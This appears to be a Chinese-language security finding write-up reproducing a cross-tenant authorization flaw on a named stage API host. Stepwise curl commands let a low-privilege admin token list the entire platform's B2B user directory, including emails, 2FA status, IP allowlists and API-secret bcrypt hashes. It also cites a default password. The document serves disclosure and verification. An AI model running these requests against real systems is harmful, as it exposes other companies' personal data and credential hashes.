# eXlr8 stage /v1/users/b2b —— 普通 DP_ADMIN 跨租户读取全平台 B2B 用户目录

## 适用条件
- 目标为 eXlr8 平台上游服务：`{stage|prod}-platform-exlr8.exlr8now.com`（Go 服务 `platformExlr8`），同族 CRM 主机为 `{stage|prod}-platform-<brand>-crm.<domain>`。
- 需要**一枚任意 DP_ADMIN 角色的 B2B 账号**（普通租户管理员即可，不需要平台管理员/超管）。
- **必须直连**：本机 mitmproxy 与该主机 TLS 握手失败，`requests` 用 `trust_env=False` / `curl --noproxy '*'`，否则会拿到假阴性。
- 该主机对 `/v1/zz-<随机>` 这类未定义路径回 `401 | 103B {"error":"unauthenticated","errCode":"UNAUTHORIZED"}` —— 先记下这个全局门形状作为基线。

## 复现步骤

### 0) 基线（证明全局鉴权门是正常的）
```bash
S=https://stage-platform-exlr8.exlr8now.com
curl -sk --noproxy '*' -D - -o /dev/null "$S/v1/zz-$(openssl rand -hex 6)"
# 期望 401 / 103B / {"error":"unauthenticated","errCode":"UNAUTHORIZED"}
```

### 1) 取得一个普通 DP_ADMIN 的 Bearer token
```bash
curl -sk --noproxy '*' -X POST "$S/v1/users/b2b/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<任意 DP_ADMIN 账号>","password":"<口令>"}'
# 200 | ~871B
# {"token":"eyJ...","user":{"userID":"<uuid>","email":"...","role":"DP_ADMIN",
#   "isVerified":true,"twoFactorEnabled":false}}
```
判据：`user.role` 必须是 DP_ADMIN 或更低（DP_ADMIN_WITH_STORE 亦可），**不是**平台级管理员 —— 这样才能证明是「低权角色拿到平台级读权」。

### 2) 主判据：跨租户读取全平台 B2B 用户目录
```bash
TOKEN='<上一步 token>'
curl -sk --noproxy '*' "$S/v1/users/b2b?limit=100" \
  -H "Authorization: Bearer $TOKEN" -H 'Accept: */*' \
  -o users.json -w '%{http_code} %{size_download}\n'
# 期望 200 | ~31886B（默认 limit 也回 ~5264B）
```
响应结构：
```json
{"pagination":{"nextCursor":"<cursor>","hasMore":true},
 "users":[
   {"userid":"<uuid>","email":"<other-company-a>.com 账号","role":"DP_ADMIN","isverified":true,
    "ispasswordreset":false,"twofactorenabled":false,"allowedips":[],
    "apisecret":{"maskedSecret":"$2a$****...","description":"...","createdat":"..."}},
   {"userid":"<uuid>","email":"<other-company-b>.com 账号","role":"DP_ADMIN",
    "allowedips":["<ip>"],"apisecret":{...}},
   {"userid":"<uuid>","email":"<other-company-c>.com 账号","role":"DP_ADMIN_WITH_STORE",...}
 ]}
```
判据：首屏 `users[].email` 必须出现**至少两家不同公司/域名**的账号（本目标首屏即 3 家），且 `pagination.hasMore=true` 可继续翻页 —— 这才是「跨租户」，不是本租户列表。

### 3) 决定性对照：prod 同族主机同路径必须被拒
```bash
P=https://prod-platform-exlr8.exlr8now.com
curl -sk --noproxy '*' "$P/v1/users/b2b?limit=100" -H "Authorization: Bearer <prod 低权 token>"
# 期望 403 | 103B | {"error":"Action not allowed","errCode":"FORBIDDEN","requestId":"..."}
# 同 token：/v1/user-roles → 401|111；/v1/cohorts、/v1/products → 403|103
```
这一发是本条的核心：**角色更低的账号在 stage 拿到更宽的读权**，说明是 stage 侧授权判定缺失，而不是接口本来就这么设计。

### 4) 租户维度对照（说明不是整个上游放开）
```bash
for dp in <6 个他人 dpID>; do
  curl -sk --noproxy '*' -o /dev/null -w "$dp %{http_code} %{size_download}\n" \
    "$S/v1/delivery-partners/$dp/wallet/balance" -H "Authorization: Bearer $TOKEN"
  curl -sk --noproxy '*' -o /dev/null -w "$dp %{http_code} %{size_download}\n" \
    "$S/v1/orders/b2b/delivery-partners/$dp" -H "Authorization: Bearer $TOKEN"
done
# 期望全部 403 | 103B，且与随机 dpID 的响应逐字节同形
```
⇒ 业务对象仍按 dpID 隔离；缺口只在「平台级用户目录集合」这一类端点。

### 5) 同 token 的其它放大面（可选，登记用）
- `GET /v1/user-roles` → 200 / ~26669B：全角色 × features 权限矩阵（含各业务功能位）。
- `GET /v1/jobs` → 200 / ~3838B：本 DP 的报表任务 + 公开 S3 桶的 CSV 直链。

## 影响边界（不可超卖）
- 已证实：任意测试租户管理员可离线导出**全平台 B2B 账号清单** —— 邮箱（= 登录名）、角色、是否验证/是否待改密/是否开 2FA、IP 白名单，以及每个账号 `apisecret` 的 **bcrypt 哈希**（`$2a$` 前缀）与描述。
- 未证实：`maskedSecret` 是脱敏哈希（非明文 secret），未见可逆或直接换票路径；未做全量翻页枚举；**未对目录内账号做任何口令验证**（硬约束）。
- 定 medium：跨租户 PII + 凭据哈希/白名单泄露，非直接接管。
- 该目录与弱口令面（kb#1383，`/v1/users/b2b/login` + `Test@123`）共享前置但缺陷点不同：kb#1383 是「弱凭据本身」，本条是「拿到低权 token 后能读什么」。

## 证伪条件
1. stage 同路径对普通 DP_ADMIN 返回 403/401 → 授权判定已补，本条不成立。
2. 响应实际只含本租户账号 → 「跨租户」结论推翻。
3. `apisecret.maskedSecret` 变成明文 secret → 升级为 critical。

## 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| TLS 握手失败 / 000 | 走了本机 mitmproxy；改 `--noproxy '*'` 或 `requests(trust_env=False)` |
| 401 / 103B | token 缺失/过期；先重跑登录，确认 `role` 字段 |
| 200 但只有本租户账号 | 打到了 CRM 主机或 prod；确认 Host 是 `stage-platform-exlr8.exlr8now.com` |
| 403 / 103B | 该主机/该环境已补授权判定，或 token 角色是平台级但路径不同；按证伪条件 1 判死 |
| 返回体被截断/异常 | 代理改写响应；必须直连复测 |